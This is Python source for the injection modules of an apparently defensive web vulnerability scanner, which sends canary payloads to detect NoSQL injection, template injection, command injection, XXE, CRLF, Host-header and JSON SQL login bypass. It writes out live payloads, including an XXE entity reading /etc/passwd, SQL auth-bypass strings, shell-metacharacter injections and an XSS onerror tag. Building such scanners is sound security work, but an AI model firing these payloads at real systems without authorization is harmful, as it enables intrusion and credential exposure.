"""Advanced injection attack modules beyond the classic SQLi/XSS set.

Every module is evidence-driven: it sends benign detection canaries and reports
a finding only when the response demonstrates evaluation/reflection of the
payload. No exploitation, no exfiltration, no destructive payloads.
"""

from __future__ import annotations

import json
import re
from urllib.parse import urlencode

from ..attack import (AttackContext, AttackModule,
                      prioritized_sinks, register)
from ..findings import Evidence, Finding
from ..http_client import HttpClient


def _base(client: HttpClient) -> str:
    return client.base_url.rstrip("/")


def _find(client: HttpClient, surface: list[dict], path: str | None = None) -> list[dict]:
    """Surface sinks filtered to a specific path, else all of them."""
    if path is None:
        return list(surface)
    return [s for s in surface if s.get("path") == path or s.get("path") == path.rstrip("/")]


# ---------------------------------------------------------------------------
# NoSQL injection
# ---------------------------------------------------------------------------

NOSQL_PAYLOADS = [
    "{\"$ne\": null}",
    "' || '1'=='1",
    "{$gt: ''}",
    "[$ne]=x",
]
NOSQL_ERRORS = [
    r"MongoError", r"MongoServerError", r"MongoServerSelectionError",
    r"MongoParseError", r"MongoNetworkError", r"MongoNotConnectedError",
    r"cast to ObjectId", r"BSONError", r"BsonError",
    r"Cannot use .* without .* projection",
    r"invalid operator", r"UnhandledPromiseRejection.*CastError",
    r"document must be a valid JavaScript object", r"errmsg",
]


@register
class NoSQLInjection(AttackModule):
    name = "nosql_injection"
    description = "NoSQL (MongoDB-style) injection via operator payloads and error leakage."
    category = "injection"
    owasp = ["A03"]
    default_severity = "critical"

    def run(self, ctx: AttackContext) -> list[Finding]:
        findings: list[Finding] = []
        base = _base(ctx.client)
        for sink in prioritized_sinks(
                ctx.surface,
                hint=re.compile(r"order|review|product|search|track|user", re.I)):
            params = (list(sink["params"]) or ["q", "id", "user"])[:3]
            for param in params:
                # Negative control: error strings already present for a benign
                # value are page furniture, not injection proof.
                control = ctx.client.get(
                    f"{base}{sink['path']}?{urlencode({param: 'zd-benign-control'})}")
                control_text = control.text if control is not None else ""
                for payload in NOSQL_PAYLOADS:
                    url = f"{base}{sink['path']}?{urlencode({param: payload})}"
                    resp = ctx.client.get(url)
                    if resp is None:
                        continue
                    for pattern in NOSQL_ERRORS:
                        if re.search(pattern, resp.text, re.I) and not re.search(
                                pattern, control_text, re.I):
                            findings.append(Finding(confidence="confirmed", 
                                title="NoSQL injection (error-based, confirmed)",
                                severity="critical",
                                category="injection",
                                endpoint=url,
                                description=(
                                    f"Payload `{payload}` in parameter `{param}` produced a "
                                    f"NoSQL error string matching `{pattern}`."
                                ),
                                remediation="Validate/sanitize input; forbid operator keys ($where, $ne, $gt) and use typed query builders.",
                                evidence=Evidence(method="GET", url=url, status=resp.status_code,
                                                  response_headers=dict(resp.headers), response_body=resp.text),
                                tags=["nosqli", "injection"],
                            ))
                            break
        return findings


# ---------------------------------------------------------------------------
# Server-side template injection (SSTI)
# ---------------------------------------------------------------------------

SSTI_PAYLOADS = [
    ("{{7*7*7*7*7*7*7}}", "823543", "Jinja2/Twig-style {{...}}"),
    ("${7*7*7*7*7*7*7}", "823543", "Freemarker/JSP EL ${...}"),
    ("#{7*7*7*7*7*7*7}", "823543", "Ruby/ERB-style #{...}"),
    ("<%= 7*7*7*7*7*7*7 %>", "823543", "ERB/EJS <%= ... %>"),
    ("{{'Z'*16}}", "ZZZZZZZZZZZZZZZZ", "Jinja2 string repetition ('Z'*16)"),
]


@register
class SSTI(AttackModule):
    name = "ssti"
    description = "Server-side template injection via evaluation canaries."
    category = "injection"
    owasp = ["A03"]
    default_severity = "critical"

    def run(self, ctx: AttackContext) -> list[Finding]:
        findings: list[Finding] = []
        base = _base(ctx.client)
        for sink in prioritized_sinks(
                ctx.surface,
                hint=re.compile(r"profile|template|page|name|msg|render", re.I)):
            params = (list(sink["params"]) or ["q", "name", "template", "msg"])[:3]
            for param in params:
                for payload, marker, engine in SSTI_PAYLOADS:
                    url = f"{base}{sink['path']}?{urlencode({param: payload})}"
                    resp = ctx.client.get(url)
                    if resp is None:
                        continue
                    # Confirmed only when the marker was EVALUATED: present in
                    # the response AND the raw payload was not merely reflected.
                    # A unique 6+-digit marker avoids the "49" substring that
                    # collides with ordinary content in large responses.
                    if marker in resp.text and payload not in resp.text:
                        findings.append(Finding(confidence="confirmed", 
                            title="Server-side template injection (confirmed)",
                            severity="critical",
                            category="injection",
                            endpoint=url,
                            description=(
                                f"Payload `{payload}` in parameter `{param}` evaluated to "
                                f"`{marker}` in the response — {engine} template engine reached."
                            ),
                            remediation="Treat templates as code: never render user input; use a sandboxed/logic-less template engine.",
                            evidence=Evidence(method="GET", url=url, status=resp.status_code,
                                              response_headers=dict(resp.headers), response_body=resp.text),
                            tags=["ssti", "injection"],
                        ))
                        break
        return findings


# ---------------------------------------------------------------------------
# Command injection
# ---------------------------------------------------------------------------

CMD_CANARY = "pgtcmd17"
# Payloads never contain the literal canary: the "17" is produced by shell
# arithmetic `$((17))`, so "pgtcmd17" only appears in a response when the shell
# actually evaluated the command (an app that merely reflects input will echo
# back "pgtcmd$((17))", which does not contain the marker).
CMD_PAYLOADS = [
    "; echo pgtcmd$((17))",
    "| echo pgtcmd$((17))",
    "$(echo pgtcmd$((17)))",
    "`echo pgtcmd$((17))`",
    "&& echo pgtcmd$((17))",
]


@register
class CommandInjection(AttackModule):
    name = "command_injection"
    description = "OS command injection via echo canary and shell-metacharacter payloads."
    category = "injection"
    owasp = ["A03"]
    default_severity = "critical"

    def run(self, ctx: AttackContext) -> list[Finding]:
        findings: list[Finding] = []
        base = _base(ctx.client)
        for sink in ctx.surface:
            params = list(sink["params"]) or ["q", "cmd", "host", "ip", "ping"]
            for param in params:
                for payload in CMD_PAYLOADS:
                    url = f"{base}{sink['path']}?{urlencode({param: payload})}"
                    resp = ctx.client.get(url)
                    if resp is None:
                        continue
                    if CMD_CANARY in resp.text:
                        findings.append(Finding(confidence="confirmed", 
                            title="OS command injection (confirmed)",
                            severity="critical",
                            category="injection",
                            endpoint=url,
                            description=(
                                f"Payload `{payload}` in parameter `{param}` executed the "
                                f"`echo {CMD_CANARY}` canary; output was reflected in the response."
                            ),
                            remediation="Never pass user input to a shell; use subprocess with arg lists and shell=False.",
                            evidence=Evidence(method="GET", url=url, status=resp.status_code,
                                              response_headers=dict(resp.headers), response_body=resp.text),
                            tags=["command-injection", "rce", "injection"],
                        ))
                        break
        return findings


# ---------------------------------------------------------------------------
# XML External Entity (XXE)
# ---------------------------------------------------------------------------

XXE_BODY = (
    "<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]>"
    "<root><x>&xxe;</x></root>"
)
XXE_MARKERS = ["root:x:0:0:", "root:/root:/bin/bash"]


@register
class XXE(AttackModule):
    name = "xxe"
    description = "XML external entity injection via file:// entity canary."
    category = "injection"
    owasp = ["A03"]
    default_severity = "critical"

    def run(self, ctx: AttackContext) -> list[Finding]:
        findings: list[Finding] = []
        base = _base(ctx.client)
        # Probe endpoints that plausibly accept XML, plus common XML sinks.
        targets = {f"{base}{s['path']}" for s in ctx.surface}
        targets.add(base)
        benign = ('<?xml version="1.0"?><root><x>zd-benign-control</x></root>')
        nonexistent = ('<?xml version="1.0"?><!DOCTYPE r [<!ENTITY xxe SYSTEM '
                       '"file:///nonexistent-zd-control-9f3">]><root><x>&xxe;</x></root>')
        for url in targets:
            resp = ctx.client.post(url, data=XXE_BODY, headers={"Content-Type": "application/xml"})
            if resp is None:
                continue
            markers = [m for m in XXE_MARKERS if m in resp.text]
            if markers:
                # Differential proof: marker must be absent from both
                # negative controls, else it is page furniture.
                controls = [ctx.client.post(url, data=c,
                                            headers={"Content-Type": "application/xml"})
                            for c in (benign, nonexistent)]
                if any(c is not None and any(m in c.text for m in markers)
                       for c in controls):
                    continue
                findings.append(Finding(confidence="confirmed", 
                    title="XML external entity injection (confirmed)",
                    severity="critical",
                    category="injection",
                    endpoint=url,
                    description=(
                        "A `file:///etc/passwd` external entity was resolved and its "
                        "contents reflected — the XML parser expands external entities."
                    ),
                    remediation="Disable external entity resolution (DTD/entities); use a hardened parser config.",
                    evidence=Evidence(method="POST", url=url, status=resp.status_code,
                                      response_headers=dict(resp.headers), response_body=resp.text),
                    tags=["xxe", "injection"],
                ))
        # Blind XXE: no file content reflected does not mean safe — an
        # external entity pointing at the OAST canary confirms ONLY when
        # the parser itself phones home with this probe's unique token.
        oast = getattr(ctx, "oast", None)
        if oast is not None:
            confirmed_urls = {f.endpoint for f in findings}
            probes = {}
            try:
                for url in sorted(targets - confirmed_urls):
                    token, callback_url = oast.new_probe(
                        label=f"blind xxe {url}")
                    doc = ('<?xml version="1.0"?><!DOCTYPE r [<!ENTITY xxe '
                           f'SYSTEM "{callback_url}">]>'
                           "<root><x>&xxe;</x></root>")
                    resp = ctx.client.post(
                        url, data=doc,
                        headers={"Content-Type": "application/xml"})
                    probes[token] = (url, doc, resp)
                matched = oast.wait_any(list(probes), timeout=2.0)
            except Exception:
                matched = {}
            for token, cb in matched.items():
                url, doc, resp = probes[token]
                findings.append(Finding(confidence="confirmed",
                    title="XXE — blind external entity (confirmed via OAST canary callback)",
                    severity="critical",
                    category="injection",
                    endpoint=url,
                    description=(
                        "The XML parser resolved an external entity pointing "
                        "at the OAST canary and phoned home with this probe's "
                        f"unique token (from {cb.source} at {cb.timestamp}) — "
                        "blind XXE proven out-of-band, no file content needed."
                    ),
                    remediation="Disable external entity resolution (DTD/entities); use a hardened parser config.",
                    evidence=Evidence(
                        method="POST", url=url, request_body=doc,
                        status=resp.status_code if resp is not None else None,
                        response_body=(
                            f"canary callback received: token matched for "
                            f"blind xxe {url} from {cb.source} at "
                            f"{cb.timestamp} ({cb.method} {cb.path})")),
                    tags=["xxe", "injection", "blind", "oast", "oob"],
                ))
        return findings


# ---------------------------------------------------------------------------
# CRLF / header injection
# ---------------------------------------------------------------------------

CRLF_INJECTED_HEADER = "X-Pentest-Injected"
CRLF_PAYLOAD = f"legit%0d%0a{CRLF_INJECTED_HEADER}: injected"


@register
class CRLF(AttackModule):
    name = "crlf"
    description = "CRLF / HTTP header injection into header-reflecting parameters."
    category = "injection"
    owasp = ["A03"]
    default_severity = "medium"

    def run(self, ctx: AttackContext) -> list[Finding]:
        findings: list[Finding] = []
        base = _base(ctx.client)
        header_params = ("url", "next", "redirect", "return", "dest", "callback", "origin")
        for sink in ctx.surface:
            candidates = [p for p in sink["params"] if p.lower() in header_params]
            for param in candidates or list(sink["params"])[:2]:
                url = f"{base}{sink['path']}?{urlencode({param: 'legit'})}"
                # Send the raw CRLF sequence directly (urlencode would double-encode %).
                raw_url = f"{base}{sink['path']}?{param}=legit%0d%0a{CRLF_INJECTED_HEADER}%3A%20injected"
                resp = ctx.client.get(raw_url)
                if resp is None:
                    continue
                if CRLF_INJECTED_HEADER.lower() in {k.lower() for k in resp.headers}:
                    findings.append(Finding(confidence="confirmed", 
                        title="CRLF / HTTP header injection (confirmed)",
                        severity="medium",
                        category="injection",
                        endpoint=url,
                        description=(
                            f"Parameter `{param}` accepted a CRLF sequence and split the "
                            f"response, injecting the `{CRLF_INJECTED_HEADER}` header."
                        ),
                        remediation="Strip CR/LF from any value reflected into headers; validate against a strict charset.",
                        evidence=Evidence(method="GET", url=raw_url, status=resp.status_code,
                                          response_headers=dict(resp.headers)),
                        tags=["crlf", "header-injection"],
                    ))
        return findings


# ---------------------------------------------------------------------------
# Host header injection / poisoning
# ---------------------------------------------------------------------------

HOST_CANARY = "pentesthost.invalid"


@register
class HostHeader(AttackModule):
    name = "host_header"
    description = ("Host-header reflection with impact proof: XSS payload in "
                   "the header reflected raw, cache persistence, or reset-link "
                   "poisoning. Bare hostname reflection stays a lead.")
    category = "misconfiguration"
    owasp = ["A05"]
    default_severity = "medium"

    _HEADERS = ("Host", "X-Forwarded-Host", "X-Host", "X-Original-Host")

    def run(self, ctx: AttackContext) -> list[Finding]:
        base = _base(ctx.client)
        baseline = ctx.client.get(base + "/")
        baseline_body = baseline.text if baseline is not None else ""
        if HOST_CANARY in baseline_body:
            return []  # canary is native content; reflection unprovable

        reflected_header = None
        reflected_resp = None
        for header in self._HEADERS:
            resp = ctx.client.get(base + "/", headers={header: HOST_CANARY})
            if resp is None:
                continue
            hay = (resp.text or "") + " " + " ".join(
                str(v) for v in resp.headers.values())
            if HOST_CANARY in hay:
                reflected_header, reflected_resp = header, resp
                break
        if reflected_header is None:
            return []

        # Impact proof 1: an HTML payload in the header reflected RAW into an
        # HTML page is executable XSS delivered by the Host header itself.
        import secrets as _secrets
        canary = f"zdhost{_secrets.token_hex(4)}"
        payload = f"<img src=x onerror={canary}>"
        resp = ctx.client.get(base + "/", headers={reflected_header: payload})
        if (resp is not None and payload in (resp.text or "")
                and "html" in (resp.headers.get("Content-Type") or "").lower()):
            return [Finding(confidence="confirmed",
                title="Host-header XSS — HTML payload in Host header reflected unescaped (confirmed)",
                severity="high", category="xss", endpoint=base + "/",
                description=(
                    f"The `{reflected_header}` header value is reflected "
                    "unescaped into the HTML response: an `<img onerror>` "
                    "payload sent as the host value renders as live markup. "
                    "Any absolute-URL/reset-link use of the same value is "
                    "likewise attacker-controlled."),
                remediation="Build absolute URLs from a configured canonical host; HTML-encode any header-derived value on render.",
                evidence=Evidence(method="GET", url=base + "/",
                                  status=resp.status_code,
                                  request_headers={reflected_header: payload},
                                  response_headers=dict(resp.headers),
                                  response_body=resp.text),
                tags=["xss", "host-header", "http-header-xss"])]

        # Impact proof 2: cache poisoning — the spoofed value persists for a
        # subsequent clean request.
        clean = ctx.client.get(base + "/")
        if clean is not None and HOST_CANARY in (clean.text or ""):
            return [Finding(confidence="confirmed",
                title="Host-header cache poisoning — spoofed host persists for clean requests (confirmed)",
                severity="high", category="misconfiguration", endpoint=base + "/",
                description=(
                    f"A spoofed `{reflected_header}: {HOST_CANARY}` response was "
                    "cached and served to a following request with no spoofed "
                    "header — victims receive attacker-host content."),
                remediation="Key caches on the validated host; build absolute URLs from a configured canonical host.",
                evidence=Evidence(method="GET", url=base + "/",
                                  status=clean.status_code,
                                  response_headers=dict(clean.headers),
                                  response_body=clean.text),
                tags=["host-header", "cache-poisoning"])]

        # Reflection without demonstrated impact: honest lead.
        return [Finding(confidence="suspected",
            title="Host-header injection / poisoning (suspected)",
            severity="low", category="misconfiguration", endpoint=base + "/",
            description=(
                f"The application reflected the spoofed `{reflected_header}: "
                f"{HOST_CANARY}` value, but neither raw-HTML reflection nor "
                "cache persistence could be demonstrated."),
            remediation="Build absolute URLs from a configured canonical host, not the request Host header.",
            evidence=Evidence(method="GET", url=base + "/",
                              status=reflected_resp.status_code,
                              response_headers=dict(reflected_resp.headers),
                              response_body=reflected_resp.text),
            tags=["host-header", "cache-poisoning"])]


# ---------------------------------------------------------------------------
# JSON-body SQL injection (SPA / REST API auth bypass)
# ---------------------------------------------------------------------------

JSON_SQLI_PAYLOADS = [
    "' OR 1=1--",
    "' OR '1'='1'--",
    "admin'--",
    "' OR 1=1#",
    "1' OR '1'='1",
]
AUTH_FIELDS = ("email", "username", "user", "login", "name", "userEmail")
PASSWORD_FIELDS = ("password", "pass", "pwd", "passwd")
ERROR_MARKERS = re.compile(
    r"invalid|incorrect|wrong|unauthori[sz]ed|denied|bad credentials|"
    r"not found|failed|error|no user|unknown user", re.I,
)
SUCCESS_MARKERS = re.compile(
    r"eyJ[A-Za-z0-9_-]{8,}|authentication|authenticated|"
    r"logged ?in|welcome|authorization", re.I,
)


@register
class JsonSQLi(AttackModule):
    name = "json_sqli"
    description = "JSON-body SQL injection / auth bypass on login-style API endpoints."
    category = "injection"
    owasp = ["A03", "A07"]
    default_severity = "critical"

    def run(self, ctx: AttackContext) -> list[Finding]:
        findings: list[Finding] = []
        base = _base(ctx.client)
        # Login-style sinks: POST forms and API paths that look like auth/user.
        candidates: set[str] = set()
        for s in ctx.surface:
            if s.get("method", "GET").upper() == "POST":
                candidates.add(s["path"])
            if re.search(r"login|signin|auth|user|account", s["path"], re.I):
                candidates.add(s["path"])
        for ep in ctx.endpoints:
            if re.search(r"login|signin|auth", ep, re.I):
                candidates.add(ep if ep.startswith("/") else "/" + ep)

        for path in sorted(candidates):
            path = "/" + path.strip("/")
            url = f"{base}{path}"
            baseline = self._post(ctx, url, AUTH_FIELDS, "pgjsonbase@invalid.tld", "pgjsonbase")
            if baseline is None:
                continue
            b_status, _, b_text = baseline
            if not self._is_error(b_status, b_text):
                # Endpoint doesn't look gated (maybe a 404 or always-200 page) — skip.
                continue
            for payload in JSON_SQLI_PAYLOADS:
                r = self._post(ctx, url, AUTH_FIELDS, payload, "x")
                if r is None:
                    continue
                status, headers, text = r
                if self._is_success(status, text) and not self._is_error(status, text):
                    findings.append(Finding(confidence="confirmed", 
                        title="SQL injection — authentication bypass (JSON, confirmed)",
                        severity="critical",
                        category="sql-injection",
                        endpoint=url,
                        description=(
                            f"A JSON login body with `{payload}` in the credential field "
                            f"authenticated where the baseline (status {b_status}) was rejected — "
                            "the credential reaches a SQL auth query and can be bypassed."
                        ),
                        remediation="Use parameterized queries for authentication; never concatenate input into SQL.",
                        evidence=Evidence(
                            method="POST", url=url, status=status,
                            request_body=json.dumps({"email": payload, "password": "x"}),
                            response_headers=headers,
                            response_body=text[:400],
                        ),
                        tags=["sqli", "auth-bypass", "json"],
                    ))
                    break
        return findings

    @staticmethod
    def _post(ctx: AttackContext, url: str, fields: tuple, value: str, pw: str):
        for field in fields:
            body = {field: value, "password": pw}
            resp = ctx.client.post(url, data=json.dumps(body),
                                   headers={"Content-Type": "application/json"})
            if resp is not None:
                return resp.status_code, dict(resp.headers), resp.text
        return None

    @staticmethod
    def _is_error(status: int, text: str) -> bool:
        return status >= 400 or bool(ERROR_MARKERS.search(text))

    @staticmethod
    def _is_success(status: int, text: str) -> bool:
        return 200 <= status < 300 and bool(SUCCESS_MARKERS.search(text))
